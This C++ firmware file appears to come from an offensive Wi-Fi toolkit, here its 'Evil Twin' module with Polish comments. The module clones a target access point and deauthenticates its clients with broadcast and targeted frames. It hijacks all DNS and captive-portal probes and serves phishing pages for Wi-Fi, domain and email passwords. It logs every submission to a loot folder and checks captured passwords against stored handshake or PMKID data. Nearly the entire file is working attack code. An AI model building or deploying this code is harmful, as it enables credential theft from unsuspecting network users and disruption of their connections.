#include "modules/wifi/EvilTwin.h"

#include <ctype.h>
#include <SD.h>
#include <WiFi.h>
#include <esp_wifi.h>

#include "boruta_config.h"
#include "core/ModuleManager.h"
#include "core/Settings.h"
#include "core/TargetStore.h"
#include "crypto/WpaCrypto.h"
#include "ui/Theme.h"
#include "ui/Ui.h"

namespace boruta {

// Wspólny styl portali (wbudowane szablony).
#define PORTAL_HEAD \
  "<!doctype html><html><head><meta charset=utf-8>" \
  "<meta name=viewport content='width=device-width,initial-scale=1'>" \
  "<title>WiFi</title><style>body{font-family:sans-serif;background:#f2f2f2;margin:0;padding:40px}" \
  ".c{max-width:360px;margin:auto;background:#fff;padding:24px;border-radius:10px;box-shadow:0 2px 10px #0002}" \
  "h2{margin:0 0 4px}p{color:#666;font-size:14px}input{width:100%;padding:12px;margin:8px 0;" \
  "border:1px solid #ccc;border-radius:6px;box-sizing:border-box}button{width:100%;padding:12px;" \
  "background:#1a73e8;color:#fff;border:0;border-radius:6px;font-size:15px}</style></head><body><div class=c>"

// @wifi_pass — phishing hasła Wi-Fi (udawana aktualizacja routera).
static const char* kWifiPass = PORTAL_HEAD
  "<h2>Aktualizacja oprogramowania routera</h2>"
  "<p>Aby dokończyć aktualizację, wprowadź ponownie hasło sieci Wi-Fi.</p>"
  "<form method=post action=/login>"
  "<input name=pwd type=password placeholder='Hasło Wi-Fi' autofocus>"
  "<button type=submit>Zatwierdź</button></form></div></body></html>";

// @ad_login — poświadczenia domenowe (login + hasło).
static const char* kAdLogin = PORTAL_HEAD
  "<h2>Wymagane logowanie</h2>"
  "<p>Zaloguj się kontem domenowym, aby uzyskać dostęp do sieci.</p>"
  "<form method=post action=/login>"
  "<input name=usr placeholder='Domena\\użytkownik' autofocus>"
  "<input name=pwd type=password placeholder='Hasło'>"
  "<button type=submit>Zaloguj</button></form></div></body></html>";

// @generic — neutralne logowanie (email + hasło).
static const char* kGeneric = PORTAL_HEAD
  "<h2>Dostęp do internetu</h2>"
  "<p>Zaloguj się, aby kontynuować korzystanie z sieci.</p>"
  "<form method=post action=/login>"
  "<input name=usr type=email placeholder='Adres e-mail' autofocus>"
  "<input name=pwd type=password placeholder='Hasło'>"
  "<button type=submit>Zaloguj się</button></form></div></body></html>";

static const char* portalByName(const String& n) {
  if (n == "@ad_login") return kAdLogin;
  if (n == "@generic")  return kGeneric;
  return kWifiPass;                      // @wifi_pass / domyślny
}

namespace {
// Ramka deauth nadawana przez interfejs AP (override sanity-check jest globalny,
// zdefiniowany w Deauth.cpp). src/bssid = oryginał, dest = broadcast.
uint8_t kEtDeauth[26] = {
  0xC0, 0x00, 0x00, 0x00,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x07, 0x00
};
void etSendDeauth(const uint8_t* bssid, const uint8_t* dest, bool disassoc) {
  memcpy(kEtDeauth + 4, dest, 6);
  memcpy(kEtDeauth + 10, bssid, 6);
  memcpy(kEtDeauth + 16, bssid, 6);
  kEtDeauth[0] = disassoc ? 0xA0 : 0xC0;
  esp_wifi_80211_tx(WIFI_IF_AP, kEtDeauth, sizeof(kEtDeauth), false);
}

// hex -> bajty; zwraca liczbę zapisanych bajtów (<= maxn).
int hex2bytes(const String& h, uint8_t* out, int maxn) {
  int n = 0;
  for (int i = 0; i + 1 < (int)h.length() && n < maxn; i += 2) {
    auto nib = [](char c) -> int {
      if (c >= '0' && c <= '9') return c - '0';
      if (c >= 'a' && c <= 'f') return c - 'a' + 10;
      if (c >= 'A' && c <= 'F') return c - 'A' + 10;
      return -1;
    };
    int hi = nib(h[i]), lo = nib(h[i + 1]);
    if (hi < 0 || lo < 0) break;
    out[n++] = (uint8_t)((hi << 4) | lo);
  }
  return n;
}

String toHexS(const uint8_t* p, int n) {
  static const char* h = "0123456789abcdef";
  String s; s.reserve(n * 2);
  for (int i = 0; i < n; ++i) { s += h[p[i] >> 4]; s += h[p[i] & 0xF]; }
  return s;
}

// Pole nr `idx` z linii rozdzielanej '*' (format 22000).
String field(const String& line, int idx) {
  int start = 0, f = 0;
  for (int i = 0; i <= (int)line.length(); ++i) {
    if (i == (int)line.length() || line[i] == '*') {
      if (f == idx) return line.substring(start, i);
      ++f; start = i + 1;
    }
  }
  return "";
}
}  // namespace

void EvilTwin::loadPortal() {
  portalHtml_ = "";
  // Wybór portalu per moduł: Fake AP vs Evil Twin.
  String sel = portalOverride_.length() ? portalOverride_
             : fakeAp_ ? Settings::instance().portalFakeAp()
                       : Settings::instance().portalEvilTwin();

  if (sel.startsWith("@")) {                       // wbudowany szablon
    portalHtml_ = portalByName(sel);
    portalName_ = sel;
    return;
  }
  // inaczej: plik z /boruta/portals/
  if (Hal::instance().sdReady()) {
    String path = String(BORUTA_ROOT) + "/portals/" + sel;
    if (SD.exists(path)) {
      File f = SD.open(path);
      if (f) { while (f.available()) portalHtml_ += (char)f.read(); f.close(); }
      if (portalHtml_.length()) { portalName_ = "SD:" + sel; return; }
    }
  }
  portalHtml_ = kWifiPass; portalName_ = "wbudowany";   // fallback
}

void EvilTwin::handleRoot() {
  server_.send(200, "text/html", portalHtml_);
}

void EvilTwin::handleNotFound() {
  // Captive portal: NIE polegamy na podążaniu za 302 — serwujemy portal (200) dla
  // KAŻDEJ nieznanej ścieżki. Sondy wykrywania captive (Apple /hotspot-detect.html,
  // Android /generate_204 i /gen_204, Windows /connecttest.txt i /ncsi.txt) dostają
  // HTML zamiast oczekiwanej odpowiedzi (204/„Success”/„Microsoft NCSI”), więc OS
  // oznacza sieć jako „wymaga logowania” i sam otwiera nasz portal. DNS jest już
  // wildcardowy (wszystkie domeny -> IP AP), więc każdy host trafia tutaj.
  handleRoot();
}

// Wczytaj materiał weryfikacyjny (PMKID/handshake) z /loot .22000 dla celu.
// Ścieżka jak w module Handshake: /loot/hs_<ssid16>_<BSSID[3..5]>.22000.
void EvilTwin::loadVerifyMaterial() {
  psk_ = PskState::NoMaterial;
  havePmkid_ = haveHs_ = false;
  if (!haveBssid_ || !Hal::instance().sdReady()) return;

  String s;
  for (size_t i = 0; i < ssid_.length() && s.length() < 16; ++i) {
    char c = ssid_[i];
    s += (isalnum((unsigned char)c) || c == '-' || c == '_') ? c : '_';
  }
  if (s.isEmpty()) s = "net";
  char tail[8]; snprintf(tail, sizeof(tail), "%02X%02X%02X", bssid_[3], bssid_[4], bssid_[5]);
  String path = String(BORUTA_DIR_LOOT) + "/hs_" + s + "_" + tail + ".22000";

  File f = SD.open(path, FILE_READ);
  if (!f) return;
  while (f.available()) {
    String line = f.readStringUntil('\n'); line.trim();
    if (line.startsWith("WPA*01*")) {                       // PMKID
      if (hex2bytes(field(line, 2), mPmkid_, 16) == 16 &&
          hex2bytes(field(line, 3), mAp_, 6) == 6 &&
          hex2bytes(field(line, 4), mSta_, 6) == 6)
        havePmkid_ = true;
    } else if (line.startsWith("WPA*02*")) {                // 4-way (MIC)
      uint8_t ap[6], sta[6], mic[16], an[32];
      int el = hex2bytes(field(line, 7), mEapol_, sizeof(mEapol_));
      if (el >= 99 &&
          hex2bytes(field(line, 2), mic, 16) == 16 &&
          hex2bytes(field(line, 3), ap, 6) == 6 &&
          hex2bytes(field(line, 4), sta, 6) == 6 &&
          hex2bytes(field(line, 6), an, 32) == 32) {
        memcpy(mMic_, mic, 16); memcpy(mAp_, ap, 6); memcpy(mSta_, sta, 6); memcpy(mAnonce_, an, 32);
        mEapolLen_ = el;
        memcpy(mSnonce_, mEapol_ + 17, 32);                 // key=eapol+4, nonce=key+13
        mKeyver_ = (((int)mEapol_[5] << 8) | mEapol_[6]) & 0x07;
        if (mKeyver_ != 1 && mKeyver_ != 2) mKeyver_ = 2;
        haveHs_ = true;
      }
    }
  }
  f.close();
  if (havePmkid_ || haveHs_) psk_ = PskState::Await;

  // Self-test krypto + diagnostyka materiału do /loot/eviltwin.log (jednorazowo).
  cryptoOk_ = wpa::selftest();
  if (Hal::instance().sdReady()) {
    Hal::instance().ensureDir(BORUTA_DIR_LOOT);
    File lf = SD.open(String(BORUTA_DIR_LOOT) + "/eviltwin.log", FILE_APPEND);
    if (lf) {
      String d = String("[DBG] selftest=") + (cryptoOk_ ? "OK" : "FAIL") +
                 " ssid=" + ssid_ +
                 " pmkid=" + (havePmkid_ ? "tak" : "nie") +
                 " hs=" + (haveHs_ ? "tak" : "nie") + " keyver=" + mKeyver_;
      if (havePmkid_) d += " PMKID=" + toHexS(mPmkid_, 16) + " AP=" + toHexS(mAp_, 6) + " STA=" + toHexS(mSta_, 6);
      if (haveHs_) d += " eaplen=" + String(mEapolLen_) + " MIC=" + toHexS(mMic_, 16) + " AP=" + toHexS(mAp_, 6) + " STA=" + toHexS(mSta_, 6);
      lf.println(d); lf.close();
    }
  }
}

bool EvilTwin::verifyPass(const String& pass) {
  if (havePmkid_ && wpa::verifyPmkid(pass, ssid_, mAp_, mSta_, mPmkid_)) return true;
  if (haveHs_ && wpa::verifyMic(pass, ssid_, mAp_, mSta_, mAnonce_, mSnonce_,
                                mEapol_, mEapolLen_, mKeyver_, mMic_)) return true;
  return false;
}

void EvilTwin::handleCapture() {
  // Zbierz wszystkie pola formularza.
  String line = "t=" + String(millis());
  line += " ip=" + server_.client().remoteIP().toString();
  for (int i = 0; i < server_.args(); ++i) {
    if (server_.argName(i) == "plain") continue;
    line += " " + server_.argName(i) + "=" + server_.arg(i);
  }
  lastCred_ = line;
  ++creds_;

  String pwd = server_.arg("pwd");

  // Weryfikacja PSK względem materiału (jeśli jest). Collect, gdy brak materiału.
  bool verified = false, wrong = false;
  if (psk_ != PskState::NoMaterial && pwd.length()) {
    if (verifyPass(pwd)) { verified = true; psk_ = PskState::Correct; confirmedPsk_ = pwd; }
    else                 { wrong = true;    psk_ = PskState::Wrong; }
  }

  if (Hal::instance().sdReady()) {
    Hal::instance().ensureDir(BORUTA_DIR_LOOT);
    String logPath = String(BORUTA_DIR_LOOT) + "/eviltwin.log";
    // Retry z remountem — przechwycone poświadczenia nie mogą zginąć po cichu.
    File f = SD.open(logPath, FILE_APPEND);
    if (!f && Hal::instance().sdRemount()) f = SD.open(logPath, FILE_APPEND);
    if (f) {
      const char* tag = verified ? "[CONFIRMED] " : (wrong ? "[WRONG] " : "");
      f.println(String(tag) + "[" + ssid_ + "] " + line);
      // Diagnostyka: dla odrzuconego hasła policz PMKID i pokaż obok przechwyconego.
      if (wrong && havePmkid_ && pwd.length()) {
        uint8_t k[32], calc[16];
        if (wpa::pmk(pwd, ssid_, k)) {
          wpa::pmkid(k, mAp_, mSta_, calc);
          f.println(String("[DBG] calcPMKID=") + toHexS(calc, 16) + " capPMKID=" + toHexS(mPmkid_, 16));
        }
      }
      f.close();
    }
  }

  if (verified) {
    server_.send(200, "text/html",
      "<html><head><meta charset=utf-8></head><body style='font-family:sans-serif;padding:40px'>"
      "<h3>Połączono</h3><p>Dziękujemy, połączenie zostało przywrócone.</p></body></html>");
  } else if (wrong) {
    // Błędne hasło -> wróć do portalu po chwili (re-prompt).
    server_.send(200, "text/html",
      "<html><head><meta charset=utf-8><meta http-equiv=refresh content='2;url=/'></head>"
      "<body style='font-family:sans-serif;padding:40px'>"
      "<h3>Błędne hasło</h3><p>Spróbuj ponownie...</p></body></html>");
  } else {
    // Collect (brak materiału do weryfikacji) — udajemy łączenie.
    server_.send(200, "text/html",
      "<html><head><meta charset=utf-8></head><body style='font-family:sans-serif;padding:40px'>"
      "<h3>Łączenie...</h3><p>Proszę czekać.</p></body></html>");
  }
  if (mgr_) mgr_->invalidate();
}

void EvilTwin::onEnter() {
  loadPortal();

  // SSID nie może być pusty — WiFi.softAP("") potrafi się wywrócić / nie wstać.
  if (ssid_.isEmpty()) ssid_ = "boruta";

  // Defensywa: jeśli poprzedni moduł zostawił promiscuous (sniffer/pwnagotchi),
  // wyłącz zanim przełączymy na AP — przejście promiscuous->AP bywa niestabilne.
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);

  WiFi.mode(WIFI_AP);

  if (deauthOn_) {
    // Tryb deauth-assisted: NIE klonujemy BSSID (deauth od sklonowanego BSSID
    // zrzucałby naszych klientów). Stajemy na kanale celu i zrzucamy oryginał.
    WiFi.softAP(ssid_.c_str(), nullptr, channel_ > 0 ? channel_ : 1);
  } else {
    // Klon BSSID: ustaw MAC softAP na BSSID celu PRZED softAP (ten sam SSID+BSSID).
    if (haveBssid_) {
      uint8_t mac[6]; for (int i = 0; i < 6; ++i) mac[i] = bssid_[i];
      mac[0] &= ~0x01;                      // AP MAC musi być unicast (bit0=0)
      esp_wifi_set_mac(WIFI_IF_AP, mac);
    }
    WiFi.softAP(ssid_.c_str());
  }
  delay(200);
  IPAddress ip = WiFi.softAPIP();

  dns_.start(53, "*", ip);                 // przekieruj wszystkie DNS na AP

  server_.on("/", HTTP_ANY, [this]() { handleRoot(); });
  server_.on("/login", HTTP_POST, [this]() { handleCapture(); });
  // Typowe URL-e wykrywania captive portalu -> 302 na portal (mocniejszy trigger
  // niż zwrot treści: Windows/Android/iOS pokazują wtedy baner "wymagane logowanie").
  server_.onNotFound([this]() { handleNotFound(); });
  server_.begin();

  if (!fakeAp_) loadVerifyMaterial();  // wczytaj PMKID/handshake dla weryfikacji PSK

  running_ = true;
  if (mgr_) mgr_->invalidate();
}

void EvilTwin::onExit() {
  server_.stop();
  dns_.stop();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_STA);
  running_ = false;
}

void EvilTwin::tick(uint32_t now) {
  if (running_) {
    dns_.processNextRequest();
    server_.handleClient();

    if (deauthOn_ && haveBssid_ && now - lastDeauth_ > 100) {
      lastDeauth_ = now;
      static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
      for (int i = 0; i < 3; ++i) {     // mała seria: zrzuca klientów oryginału
        etSendDeauth(bssid_, bcast, false);
        etSendDeauth(bssid_, bcast, true);
        deauthSent_ += 2;
      }
      // CELOWANY unicast do znanych klientów oryginału (TargetStore — karmiony m.in.
      // przez sniffer Deautha/Survey). Broadcast bywa ignorowany; unicast skuteczniej
      // zrzuca konkretną STA na bliźniaka. Parytet z Handshake/Deauth.
      for (auto& s : TargetStore::instance().stations()) {
        if (memcmp(s.ap_bssid, bssid_, 6) != 0) continue;
        etSendDeauth(bssid_, s.mac, false);
        ++deauthSent_;
      }
    }
  }
  if (now - lastDraw_ > 700) { lastDraw_ = now; if (mgr_) mgr_->invalidate(); }
}

void EvilTwin::handleKey(const InputEvent& ev) {
  if (ev.key == Key::Back && mgr_) mgr_->pop();
}

void EvilTwin::draw(M5GFX& g) {
  auto& hal = Hal::instance();
  ui::drawStatusBar(g, title(), hal.sdReady(), hal.batteryLevel(), hal.isCharging());

  const int top = theme::STATUS_H + 2;
  g.setTextSize(1);                 // anty-migotanie: bez pełnego fillRect
  g.setTextDatum(top_left);

  int y = top;
  ui::drawStatusWord(g, y, running_ ? "AKTYWNY" : "zatrzymany",
                     running_ ? theme::DANGER : theme::DIM); y += 14;

  auto line = [&](const char* l, const String& v, uint16_t c = theme::FG) {
    ui::drawField(g, y, l, v, c, 74); y += 11;
  };
  String ssidShow = ssid_; if (ssidShow.length() > 18) ssidShow = ssidShow.substring(0, 18);
  line("SSID", ssidShow, theme::ACCENT);
  line("BSSID", WiFi.softAPmacAddress());
  IPAddress ip = WiFi.softAPIP();
  line("IP", ip.toString(), ip[0] ? theme::FG : theme::DANGER);   // 0.0.0.0 = AP nie wstał
  line("Szablon", portalName_);
  line("Klienci", String(WiFi.softAPgetStationNum()));
  line("Poswiadcz.", String((int)creds_), creds_ ? theme::OK : theme::FG);
  if (!fakeAp_) {
    const char* st = psk_ == PskState::Correct ? "POTWIERDZONE"
                   : psk_ == PskState::Wrong    ? "bledne"
                   : psk_ == PskState::Await    ? "czekam na haslo"
                                                : "collect (brak mat.)";
    uint16_t c = psk_ == PskState::Correct ? theme::OK
               : psk_ == PskState::Wrong   ? theme::DANGER : theme::DIM;
    String v = (psk_ == PskState::Correct && confirmedPsk_.length()) ? confirmedPsk_ : String(st);
    line("PSK", v, c);
    if ((havePmkid_ || haveHs_) && !cryptoOk_)
      line("Krypto", "SELF-TEST FAIL", theme::DANGER);
  }
  if (deauthOn_)
    line("Deauth", String("k") + (int)channel_ + " / " + (int)deauthSent_, theme::DANGER);

  g.setTextColor(theme::WARN, theme::BG);

  ui::drawKeyHints(g, "[`]Wstecz (stop)");
}

}  // namespace boruta
